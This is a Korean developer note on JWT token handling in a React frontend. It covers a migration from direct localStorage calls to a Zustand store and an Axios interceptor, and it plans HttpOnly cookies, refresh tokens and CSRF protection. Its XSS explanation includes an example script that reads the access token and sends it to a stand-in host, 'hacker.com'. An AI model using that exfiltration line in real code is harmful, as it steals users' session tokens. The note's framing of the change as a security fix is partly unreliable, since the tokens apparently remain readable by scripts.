# JWT 토큰 보안 개선

## 📌 변경 사항

### ❌ 이전 방식 (취약)
```javascript
// localStorage에 직접 접근
const token = localStorage.getItem('access_token');
axios.get('/api/endpoint', {
    headers: { Authorization: `Bearer ${token}` }
});
```

**문제점:**
- XSS 공격에 취약
- 토큰 관리가 분산되어 있음
- 중앙 집중식 로그아웃 불가능

---

### ✅ 새로운 방식(개선)

#### 1. **중앙 집중식 인증 Store** (`useAuthStore.js`)
```javascript
import useAuthStore from '../store/useAuthStore';

// 토큰 저장
useAuthStore.getState().setToken(token);

// 토큰 가져오기
const token = useAuthStore.getState().getToken();

// 로그아웃
useAuthStore.getState().logout();
```

**장점:**
- 토큰 관리 중앙화
- Zustand의 반응형 상태 관리
- 일관된 에러 처리

#### 2. **Axios Interceptor** (`utils/apiClient.js`)
```javascript
import apiClient from '../utils/apiClient';

// 자동으로 토큰이 헤더에 추가됨
apiClient.get('/users/me');  // Authorization 헤더 자동 추가

// 401 에러 시 자동 로그아웃
```

**장점:**
- 모든 API 요청에 자동으로 토큰 주입
- 401 에러 시 자동 로그아웃 처리
- 코드 중복 제거

---

## 🔧 마이그레이션 가이드

### 기존 코드를 새로운 방식으로 변경하기

#### **로그인 시**
```javascript
// ❌ Before
localStorage.setItem('access_token', token);

// ✅ After
import useAuthStore from '../store/useAuthStore';
useAuthStore.getState().setToken(token);
```

#### **API 호출 시**
```javascript
// ❌ Before
const token = localStorage.getItem('access_token');
axios.get('/api/endpoint', {
    headers: { Authorization: `Bearer ${token}` }
});

// ✅ After
import apiClient from '../utils/apiClient';
apiClient.get('/endpoint');  // 토큰 자동 추가
```

#### **로그아웃 시**
```javascript
// ❌ Before
localStorage.removeItem('access_token');
navigate('/login');

// ✅ After
import useAuthStore from '../store/useAuthStore';
useAuthStore.getState().logout();
navigate('/login');
```

#### **인증 체크**
```javascript
// ❌ Before
const token = localStorage.getItem('access_token');
if (!token) navigate('/login');

// ✅ After (컴포넌트 내)
import useAuthStore from '../store/useAuthStore';
const token = useAuthStore(state => state.token);
if (!token) navigate('/login');

// ✅ After (함수 내)
const token = useAuthStore.getState().getToken();
if (!token) navigate('/login');
```

---

## 📁 수정된 파일 목록

### ✨ 새로 생성
- `src/store/useAuthStore.js` - 인증 상태 관리 Store
- `src/utils/apiClient.js` - Axios Interceptor

### 🔄 수정됨
- `src/pages/AuthCallBack.jsx` - 로그인 시 토큰 저장
- `src/pages/MainPage.jsx` - 토큰 체크 및 에러 처리
- `src/components/ProtectedRoute.jsx` - 인증 가드
- `src/components/RightSidePanel.jsx` - 로그아웃/탈퇴
- `src/hooks/usePresenceWebSocket.js` - WebSocket 연결

---

## 🚀 추가 개선 가능 사항 (선택)

### 1. **HttpOnly 쿠키로 완전 전환**
현재는 여전히 localStorage를 사용하지만, 백엔드 변경 시:
```javascript
// 백엔드가 HttpOnly 쿠키로 토큰 전송
// 프론트엔드는 토큰을 직접 다루지 않음
apiClient.get('/users/me');  // 쿠키 자동 포함
```

### 2. **토큰 갱신 (Refresh Token)**
```javascript
// apiClient.js에 추가
apiClient.interceptors.response.use(
    response => response,
    async error => {
        if (error.response?.status === 401) {
            // Refresh token으로 갱신 시도
            const newToken = await refreshToken();
            if (newToken) {
                error.config.headers.Authorization = `Bearer ${newToken}`;
                return axios(error.config);
            }
        }
        return Promise.reject(error);
    }
);
```

---

## 💡 왜 이렇게 했나요?

### XSS 공격 시나리오
```javascript
// 악성 스크립트 주입 시
<script>
    // ❌ localStorage는 JS로 바로 접근 가능
    const token = localStorage.getItem('access_token');
    fetch('https://hacker.com', { body: token });
</script>
```

### 개선된 방식의 장점
- **중앙화**: 모든 토큰 작업이 한 곳에서 관리됨
- **일관성**: Axios Interceptor로 모든 요청이 동일하게 처리
- **유연성**: HttpOnly 쿠키로 쉽게 전환 가능
- **디버깅**: Redux DevTools로 상태 추적 가능

---

## ⚠️ 주의사항

1. **기존 localStorage 접근 제거**: 모든 `localStorage.getItem('access_token')`을 `useAuthStore`로 변경
2. **Axios 대신 apiClient 사용**: 새로운 API 호출은 반드시 `apiClient` 사용
3. **컴포넌트 vs 함수**: 
   - 컴포넌트 내: `useAuthStore(state => state.token)` (반응형)
   - 함수 내: `useAuthStore.getState().getToken()` (정적)

---

## 🎯 다음 단계 (백엔드 협업 필요)

1. **HttpOnly 쿠키 전환** (선호)
   - 백엔드: JWT를 HttpOnly 쿠키로 전송
   - 프론트: localStorage 완전 제거

2. **Refresh Token 구현**
   - Access Token: 짧은 만료 시간 (15분)
   - Refresh Token: 긴 만료 시간 (7일)

3. **CSRF 보호**
   - 쿠키 사용 시 CSRF 토큰 추가
